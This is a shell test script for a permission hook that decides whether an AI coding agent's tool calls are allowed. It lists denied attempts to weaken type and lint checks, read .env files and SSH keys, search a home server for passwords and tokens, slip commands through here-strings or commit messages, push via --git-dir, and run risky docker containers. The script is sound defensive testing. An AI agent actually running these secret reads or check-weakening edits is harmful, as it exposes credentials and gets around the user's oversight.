agy deny  replace_file_content '{"TargetFile":"pyproject.toml","TargetContent":"strict = true","ReplacementContent":"strict = false"}' "$PP"
agy deny  multi_replace_file_content '{"TargetFile":"pyproject.toml","ReplacementChunks":[{"TargetContent":"strict = true","ReplacementContent":"strict = false"}]}' "$PP"
agy deny  replace '{"file_path":"pyproject.toml","old_string":"strict = true","new_string":"strict = false"}' "$PP"
agy allow replace '{"file_path":"pyproject.toml","old_string":"name = \"x\"","new_string":"name = \"y\""}' "$PP"
claude deny  Bash  '{"command":"sed -i s/strict = true/strict = false/ pyproject.toml"}' "$PP"
claude deny  Bash  '{"command":"perl -pi -e s/true/false/ pyproject.toml"}' "$PP"
claude deny  Bash  '{"command":"echo [tool.ruff] >> pyproject.toml"}' "$PP"
claude deny  Bash  '{"command":"cp /tmp/weak.toml pyproject.toml"}' "$PP"
claude deny  Bash  '{"command":"python3 -c \"open(\\\"pyproject.toml\\\",\\\"w\\\").write(\\\"\\\")\""}' "$PP"
claude deny  Bash  '{"command":"patch -p1 pyproject.toml < x.diff"}' "$PP"
claude allow Bash  '{"command":"cat pyproject.toml"}' "$PP"
claude allow Bash  '{"command":"uv add httpx"}' "$PP"
claude allow Bash  '{"command":"python3 -c \"import tomllib; tomllib.load(open(\\\"pyproject.toml\\\", \\\"rb\\\"))\""}' "$PP"

echo "== AUD-006: .env globs, symlink-then-read, searching ~/homeserver"
claude deny  Bash  '{"command":"cat .en?"}'
claude deny  Bash  '{"command":"cat .e*"}'
claude deny  Bash  '{"command":"cat config/*.en[v]"}'
claude deny  Bash  '{"command":"find . -name \"*.en[v]\""}'
claude allow Bash  '{"command":"ls *"}'
claude allow Bash  '{"command":"rm -rf build/*"}'
claude allow Bash  '{"command":"find . -name \"*.py\""}'
claude allow Bash  '{"command":"rm -rf .venv*"}'
claude deny  Glob  '{"pattern":"**/*.en[v]"}'
claude deny  Glob  '{"pattern":".en?"}'
claude deny  Grep  '{"pattern":"KEY","glob":"*.e?v"}'
claude allow Glob  '{"pattern":"**/*.py"}'
agy deny  find_by_name '{"Pattern":"*.en[v]","SearchDirectory":"."}'
claude deny  Glob  '{"pattern":"*","path":"~/homeserver"}'
claude deny  Glob  "{\"pattern\":\"**/*\",\"path\":\"$H\"}"
claude deny  Grep  '{"pattern":"x","path":"/"}'
claude allow Grep  '{"pattern":"x","path":"src"}'
agy deny  list_dir "{\"DirectoryPath\":\"$H/homeserver\"}"
agy deny  grep_search "{\"Query\":\"x\",\"SearchPath\":\"$H/homeserver\"}"
claude deny  Bash  '{"command":"find ~/homeserver -type f"}'
claude deny  Bash  '{"command":"grep -r PASSWORD ~"}'
claude deny  Bash  '{"command":"rg TOKEN /home"}'
claude allow Bash  '{"command":"grep -rn foo src/"}'
claude deny  Bash  '{"command":"ln -s /dummy/secrets /tmp/lk_test && cat /tmp/lk_test/x"}'
claude deny  Bash  '{"command":"ln -s ~/homeserver /tmp/hs"}'
claude deny  Bash  '{"command":"cp -s ~ /tmp/h"}'
ln -s "$H/homeserver" "$T/hs-link"   # link only; nothing is read through it
claude deny  Bash  "{\"command\":\"cat $T/hs-link/secrets/x\"}"
claude deny  Read  "{\"file_path\":\"$T/hs-link/secrets/x\"}"

echo "== AUD-101: agy edit_file (Target/Replacement) on pyproject.toml"
PP2="$T/pyrepo2"
mkdir -p "$PP2"
printf '[project]\nname = "x"\ndependencies = ["selectolax>=0.3"]\n\n[tool.ruff]\nline-length = 100\ntarget-version = "py312"\n\n[tool.ruff.lint]\nselect = ["E", "F"]\nignore = []\n\n[tool.mypy]\npython_version = "3.12"\nstrict = true\n' >"$PP2/pyproject.toml"
agy deny  edit_file '{"TargetFile":"pyproject.toml","Target":"line-length = 100","Replacement":"line-length = 300"}' "$PP2"
agy deny  edit_file '{"TargetFile":"pyproject.toml","Target":"target-version = \"py312\"","Replacement":"target-version = \"py38\""}' "$PP2"
agy deny  edit_file '{"TargetFile":"pyproject.toml","Target":"python_version = \"3.12\"","Replacement":"python_version = \"3.8\""}' "$PP2"
agy deny  edit_file '{"TargetFile":"pyproject.toml","Target":"select = [\"E\", \"F\"]","Replacement":"select = [\"E\"]"}' "$PP2"
agy deny  edit_file '{"TargetFile":"pyproject.toml","Target":"ignore = []","Replacement":"ignore = [\"F401\"]"}' "$PP2"
agy allow edit_file '{"TargetFile":"pyproject.toml","Target":"\"selectolax>=0.3\"","Replacement":"\"selectolax>=0.4\""}' "$PP2"
agy allow edit_file '{"TargetFile":"pyproject.toml","Target":"dependencies = [\"selectolax>=0.3\"]","Replacement":"dependencies = [\"selectolax>=0.3\", \"httpx\"]"}' "$PP2"
claude allow Edit '{"file_path":"pyproject.toml","old_string":"\"selectolax>=0.3\"","new_string":"\"selectolax>=0.4\""}' "$PP2"

echo "== AUD-102: git --git-dir / --work-tree / -C still get the push checks"
claude deny  Bash "{\"command\":\"git --git-dir=$MAINREPO/.git push\"}"
claude deny  Bash "{\"command\":\"git --git-dir $MAINREPO/.git push\"}"
claude deny  Bash "{\"command\":\"git --git-dir=$MAINREPO/.git push origin\"}"
claude deny  Bash "{\"command\":\"git --git-dir=$NOGATE/.git push origin agy/nogate\"}"
claude deny  Bash "{\"command\":\"git --git-dir $NOGATE/.git push origin agy/nogate\"}"
claude deny  Bash "{\"command\":\"git --work-tree=$NOGATE --git-dir=$NOGATE/.git push origin feature\"}"
claude deny  Bash "{\"command\":\"git -C $T --git-dir=nogate/.git push origin feature\"}"
claude deny  Bash "{\"command\":\"git --work-tree $MAINREPO push\"}" "$MAINREPO"
claude allow Bash "{\"command\":\"git --git-dir=$REPO/.git push -u origin feature\"}"
claude allow Bash "{\"command\":\"git --git-dir $REPO/.git --work-tree $REPO status\"}"

echo "== AUD-103: prose/metadata fields of agy orchestration and UI tools are not inspected"
agy allow invoke_subagent "{\"Prompt\":\"Read $REPO/.github/workflows/ci.yml and report\",\"TypeName\":\"reviewer\"}"
agy allow send_message    "{\"Message\":\"Checked $REPO/.claude/settings.json\"}"
agy allow update_steps    '{"steps":[{"title":"Check /.github/workflows/ci.yml","status":"pending"}]}'
agy allow run_command     '{"CommandLine":"ls -la","toolSummary":"Check handling of dummy.env"}'
agy allow run_command     '{"CommandLine":"ls -la","toolSummary":"Look at .github/workflows/ci.yml"}'
agy deny  run_command     '{"CommandLine":"cat dummy.env","toolSummary":"list files"}'
agy deny  run_command     '{"CommandLine":"rm -rf .github","toolSummary":"clean up"}'
agy deny  write_file      "{\"file_path\":\"$REPO/.github/workflows/ci.yml\",\"content\":\"x\",\"toolSummary\":\"notes\"}"
agy deny  edit_file       "{\"TargetFile\":\"$REPO/.claude/settings.json\",\"Target\":\"a\",\"Replacement\":\"b\",\"toolSummary\":\"x\"}"
agy deny  write_file      "{\"file_path\":\"$REPO/.env\",\"content\":\"X=1\"}"

echo "== AUD-104: here-strings are unwrapped like bash -c"
claude deny  Bash '{"command":"bash <<< '"'"'incus list'"'"'"}'
claude deny  Bash '{"command":"sh <<< '"'"'rm -rf .github'"'"'"}'
claude deny  Bash '{"command":"bash <<< '"'"'tailscale serve reset'"'"'"}'
claude deny  Bash '{"command":"bash <<<\"incus list\""}'
claude deny  Bash '{"command":"zsh -s <<< \"git push origin main\""}'
claude deny  Bash '{"command":"cd /tmp && /bin/bash <<< '"'"'incus exec x -- ls'"'"'"}'
claude allow Bash '{"command":"bash <<< '"'"'echo hello'"'"'"}'
claude allow Bash '{"command":"grep foo <<< '"'"'incus list'"'"'"}'

echo "== AUD-105: git commit messages never trigger a deny; chained commands are still checked"
claude allow Bash '{"command":"git commit -m \"docs: explain push to main\" && git push -u origin feature"}'
claude allow Bash '{"command":"git commit -m \"fix: push staging banner\" && git push -u origin feature"}'
claude allow Bash '{"command":"git commit -m \"fix: guard push -f\" && git push -u origin feature"}'
claude allow Bash '{"command":"git commit -m \"docs: migrate -> pyproject.toml\""}'
claude allow Bash '{"command":"git commit -m \"docs: refer -> .github/workflows/ci.yml\""}'
claude allow Bash '{"command":"git commit -am '"'"'never read .env or ~/.ssh'"'"'"}'
claude allow Bash '{"command":"git commit --message=\"incus list; tailscale serve reset\""}'
claude allow Bash '{"command":"git -C . commit -q -m \"a > .github/x\" -m \"push origin main\""}'
claude deny  Bash '{"command":"git commit -m \"docs\" && git push origin main"}'
claude deny  Bash '{"command":"git commit -m \"docs\" && git push -f origin feature"}'
claude deny  Bash '{"command":"git commit -m \"docs\" > .github/x"}'
claude deny  Bash '{"command":"git commit -m \"docs\" && echo x > pyproject.toml"}'
claude deny  Bash '{"command":"git commit -m \"docs\" && incus list"}'
claude deny  Bash '{"command":"git commit -m \"$(cat ~/.ssh/id_rsa)\""}'
claude deny  Bash '{"command":"git commit -n -m \"docs\""}'

echo "== user audit: docker run only for the Playwright image, --rm, no mounts, never production"
PW=mcr.microsoft.com/playwright/mcp
claude allow Bash "{\"command\":\"docker run --rm $PW:latest node -v\"}"
claude allow Bash "{\"command\":\"docker run --rm --network host --entrypoint node $PW:latest -e 'console.log(1)' http://10.77.0.10:8281/\"}"
claude allow Bash "{\"command\":\"docker run --rm -i --init --network=host --entrypoint sh $PW:latest -c 'node audit.js http://127.0.0.1:8181/'\"}"
claude allow Bash "{\"command\":\"docker run --rm $PW node -v\"}"
claude allow Bash "{\"command\":\"docker container run --rm -e URL=http://127.0.0.1:8181/ $PW:latest node -v\"}"
agy allow run_command "{\"CommandLine\":\"docker run --rm --network host --entrypoint node $PW:latest -v\"}"
claude deny  Bash '{"command":"docker run --rm alpine ls"}'
claude deny  Bash '{"command":"docker run --rm python:3.12 python -V"}'
claude deny  Bash '{"command":"docker run --rm mcr.microsoft.com/playwright:v1.50.0 node -v"}'
claude deny  Bash '{"command":"docker run --rm evil.example/mcr.microsoft.com/playwright/mcp node -v"}'
claude deny  Bash "{\"command\":\"docker run $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run -d $PW:latest\"}"
claude deny  Bash "{\"command\":\"docker run --rm -v /tmp:/tmp $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm -v data:/data $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --volume=/tmp:/x $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --mount type=tmpfs,target=/x $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --volumes-from claw-hello-preview $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --privileged $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --device /dev/sda $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --pid host $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --ipc=host $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --env-file x.env $PW:latest node -v\"}"
claude deny  Bash "{\"command\":\"docker run --rm --network host --entrypoint node $PW:latest a.js http://10.77.0.10:8081/\"}"
claude deny  Bash "{\"command\":\"docker run --rm --network host $PW:latest node a.js https://homeserver.tail74994d.ts.net:9081/\"}"
claude deny  Bash "{\"command\":\"docker run --rm $PW:latest node a.js http://localhost:8082\"}"
claude deny  Bash '{"command":"docker create --rm alpine"}'
claude allow Bash '{"command":"docker compose -f compose.yaml -f compose.preview.yaml -p claw-hello-preview up -d"}'
claude allow Bash '{"command":"docker compose -f compose.yaml -f compose.staging.yaml -p claw-hello-staging up -d"}'
claude deny  Bash '{"command":"docker compose -p claw-hello-preview up -d"}'
claude deny  Bash '{"command":"docker compose -p claw-hello up -d"}'

echo "== fails closed: a crash (exit 1) blocks, never allows"
mkdir -p "$T/badjq"
printf '#!/bin/sh\nexit 1\n' >"$T/badjq/jq" && chmod +x "$T/badjq/jq"
payload='{"tool_name":"Bash","tool_input":{"command":"ls"},"cwd":"/tmp"}'
PATH="$T/badjq:$PATH" "$HOOK" <<<"$payload" >/dev/null 2>"$T/err"; rc=$?
expect_rc 2 "$rc" "broken jq: Claude Code call is blocked"
expect_contains "$(cat "$T/err")" "failing closed" "says it is failing closed"
out="$(PATH="$T/badjq:$PATH" "$HOOK" <<<'{"toolCall":{"name":"run_command","args":{"CommandLine":"ls"}},"cwd":"/tmp"}' 2>/dev/null)"; rc=$?
[ "$rc" -eq 0 ] && [ "$(jq -r .decision <<<"$out")" = deny ] && ok "broken jq: agy call is denied" || bad "broken jq: agy got rc=$rc out=$out"
"$HOOK" <<<'{"tool_name": "Bash", "tool_input": ' >/dev/null 2>&1; rc=$?
expect_rc 2 "$rc" "malformed JSON payload is blocked"

finish
